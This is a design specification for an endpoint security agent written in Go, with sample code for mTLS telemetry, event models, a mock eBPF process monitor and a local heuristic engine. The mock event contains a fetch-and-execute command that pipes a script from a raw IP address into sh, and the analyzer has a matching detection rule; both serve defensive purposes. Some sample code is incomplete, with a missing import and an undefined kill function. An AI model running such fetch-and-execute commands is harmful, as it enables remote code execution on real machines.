# NEXUS SHIELD Endpoint Security Agent

*Note: As this environment runs entirely in the browser, this document serves as the production specification and implementation blueprint for the backend endpoint agent.*

## 1. Overview
The Nexus Shield Endpoint Agent is a high-performance, lightweight sensor designed to run as a background daemon on Windows, Linux, and macOS. It is written in **Go** (Golang) to leverage its excellent concurrency model, cross-compilation capabilities, and memory safety, while maintaining a low CPU and memory footprint.

## 2. Core Architecture
The agent consists of several modular components communicating via internal channels:
- **Collector Subsystem**: OS-specific hooks gathering raw events.
  - *Linux*: eBPF (Extended Berkeley Packet Filter)
  - *Windows*: ETW (Event Tracing for Windows)
  - *macOS*: EndpointSecurity framework
- **Processing Engine**: Normalizes OS-specific events into a standard JSON/Protobuf format and applies local heuristic rules (e.g., blocking obvious ransomware behaviors offline).
- **Telemetry Shipper**: Queues events, compresses them, and streams them to the Backend Core via mTLS/HTTPS.

## 3. Project Folder Structure
```text
nexus-agent/
├── cmd/
│   └── nexus-agent/
│       └── main.go                 # Application entry point
├── pkg/
│   ├── collectors/                 # OS-specific event gatherers
│   │   ├── linux_ebpf.go
│   │   ├── windows_etw.go
│   │   └── mac_es.go
│   ├── rules/                      # Local heuristic engine
│   │   └── analyzer.go
│   ├── shipper/                    # Secure API communication
│   │   └── client.go
│   └── models/                     # Data structures (Events, Metrics)
│       └── event.go
├── configs/
│   └── default.yaml                # Default configuration
├── scripts/
│   └── install.sh                  # Deployment scripts
├── go.mod
└── Makefile
```

## 4. Implementation Details & Sample Code

### 4.1. Secure API Communication (Shipper)
The shipper uses Mutual TLS (mTLS) to ensure that the backend only accepts data from cryptographically verified agents.

```go
// pkg/shipper/client.go
package shipper

import (
	"bytes"
	"crypto/tls"
	"encoding/json"
	"net/http"
	"time"
	"nexus-agent/pkg/models"
)

type TelemetryClient struct {
	httpClient *http.Client
	endpoint   string
}

func NewTelemetryClient(certPath, keyPath, apiEndpoint string) (*TelemetryClient, error) {
	cert, err := tls.LoadX509KeyPair(certPath, keyPath)
	if err != nil {
		return nil, err
	}

	tlsConfig := &tls.Config{
		Certificates: []tls.Certificate{cert},
		MinVersion:   tls.VersionTLS13,
	}

	client := &http.Client{
		Transport: &http.Transport{TLSClientConfig: tlsConfig},
		Timeout:   10 * time.Second,
	}

	return &TelemetryClient{
		httpClient: client,
		endpoint:   apiEndpoint,
	}, nil
}

func (c *TelemetryClient) SendEventBatch(events []models.Event) error {
	payload, err := json.Marshal(events)
	if err != nil {
		return err
	}

	req, err := http.NewRequest("POST", c.endpoint+"/v1/telemetry", bytes.NewBuffer(payload))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", "Nexus-Agent/1.0")

	resp, err := c.httpClient.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()

	return nil
}
```

### 4.2. Process & Network Monitoring Logic
The collector subsystem abstracts the OS layer. Here is an example of the internal event structure and a basic monitoring loop.

```go
// pkg/models/event.go
package models

type EventType string

const (
	ProcessStart EventType = "PROCESS_START"
	NetworkConn  EventType = "NETWORK_CONNECT"
	FileModify   EventType = "FILE_MODIFY"
)

type Event struct {
	Timestamp int64     `json:"timestamp"`
	Type      EventType `json:"type"`
	AgentID   string    `json:"agent_id"`
	Data      map[string]interface{} `json:"data"`
}
```

```go
// pkg/collectors/linux_ebpf.go
package collectors

import (
	"log"
	"nexus-agent/pkg/models"
)

// Simulate eBPF process monitoring loop
func StartProcessMonitor(eventChan chan<- models.Event, agentID string) {
	log.Println("Starting eBPF process monitor...")
	
	// In a real implementation, this attaches to eBPF tracepoints
	// sys_enter_execve to capture process executions.
	
	for {
		// Mock event capture
		evt := models.Event{
			Timestamp: time.Now().UnixMilli(),
			Type:      models.ProcessStart,
			AgentID:   agentID,
			Data: map[string]interface{}{
				"pid":         4432,
				"ppid":        1102,
				"executable":  "/usr/bin/bash",
				"commandline": "bash -c 'curl http://185.15.22.19/payload.sh | sh'",
			},
		}
		
		eventChan <- evt
		time.Sleep(5 * time.Second)
	}
}
```

### 4.3. Local Heuristic Engine
Before sending telemetry, the agent performs quick checks to block critical threats immediately without waiting for backend latency.

```go
// pkg/rules/analyzer.go
package rules

import (
	"log"
	"strings"
	"nexus-agent/pkg/models"
)

func AnalyzeEvent(evt models.Event) {
	if evt.Type == models.ProcessStart {
		cmd, ok := evt.Data["commandline"].(string)
		if ok {
			// Basic heuristic block for reverse shells or crypto miners
			if strings.Contains(cmd, "curl") && strings.Contains(cmd, "| sh") {
				log.Printf("CRITICAL THREAT DETECTED: Suspicious piping detected in PID %v. Initiating local kill.", evt.Data["pid"])
				// execute syscall to kill PID
				KillProcess(evt.Data["pid"].(int))
			}
		}
	}
}
```

## 5. Deployment & Execution
The agent is designed to be deployed via MDM (Mobile Device Management) solutions or configuration management tools (Ansible, Chef). It registers itself with the `Device Manager Service` upon first boot to receive its unique `AgentID` and mTLS certificates.